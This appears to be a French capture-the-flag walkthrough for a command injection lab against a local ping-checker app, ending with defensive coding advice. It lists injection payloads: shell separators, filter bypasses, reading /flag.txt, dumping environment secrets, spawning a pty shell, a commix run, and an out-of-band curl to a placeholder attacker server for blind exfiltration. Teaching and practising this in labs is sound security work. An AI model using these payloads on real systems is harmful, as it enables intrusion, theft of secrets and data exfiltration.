# Command Injection

Challenge cible : **http://localhost:5003/** (Ping Checker). Le champ `host` est passé à `ping -c 1 <host>` dans un shell système.

## Comment ça marche

L'appli fait (en gros) :

```python
subprocess.check_output("ping -c 1 " + host, shell=True)
```

Avec `shell=True` et une concaténation de texte, tout ce que tu mets dans `host` est interprété par le shell. Les séparateurs de commandes shell permettent d'en exécuter une deuxième.

## 1. Séparateurs à tester

```
127.0.0.1; whoami
127.0.0.1 && whoami
127.0.0.1 || whoami
127.0.0.1 | whoami
127.0.0.1 `whoami`
127.0.0.1 $(whoami)
```

```bash
curl -s http://localhost:5003/ --data-urlencode "host=127.0.0.1; whoami" -X POST
```

- `;` exécute la 2e commande quoi qu'il arrive.
- `&&` exécute la 2e seulement si la 1re réussit.
- `||` exécute la 2e seulement si la 1re échoue (utile si le filtrage casse `;`).
- `` ` `` / `$()` : substitution de commande, exécute et insère le résultat.

## 2. Lire le flag

```bash
curl -s http://localhost:5003/ -X POST --data-urlencode "host=127.0.0.1; cat /flag.txt"
```

Si `cat` est filtré, alternatives :

```
127.0.0.1; cat${IFS}/flag.txt         # IFS = separateur de champs, remplace l'espace filtré
127.0.0.1; c''at /flag.txt            # quotes vides qui ne changent rien au sens
127.0.0.1; /bin/cat /flag.txt
127.0.0.1; head /flag.txt
127.0.0.1; more /flag.txt
```

## 3. Injection "blind" (pas de sortie affichée)

Si la sortie n'est pas renvoyée dans la réponse, utiliser :

```
127.0.0.1; sleep 5                 # mesurer le délai -> confirme l'exécution
127.0.0.1; ping -c 3 127.0.0.1     # delai observable
127.0.0.1; curl http://TON_SERVEUR/preuve   # exfiltration via requête sortante (hors-bande)
```

```bash
time curl -s http://localhost:5003/ -X POST --data-urlencode "host=127.0.0.1; sleep 5"
```

## 4. Prise de contrôle plus poussée

```
127.0.0.1; id
127.0.0.1; uname -a
127.0.0.1; ls -la /
127.0.0.1; env                       # peut révéler des secrets en variables d'env
127.0.0.1; python3 -c 'import pty;pty.spawn("/bin/sh")'   # pseudo-shell interactif (si python dispo)
```

## 5. Outils

```bash
# commix : outil dédié à l'injection de commandes
commix --url="http://localhost:5003/" --data="host=127.0.0.1"
```

## À retenir pour se défendre

- Ne jamais passer d'entrée utilisateur à un shell. Utiliser `subprocess.run(["ping","-c","1",host], shell=False)` avec une liste d'arguments.
- Valider l'entrée avec une liste blanche stricte (ex: regex IP/hostname uniquement).
- Si un shell est inévitable, échapper avec `shlex.quote()`.
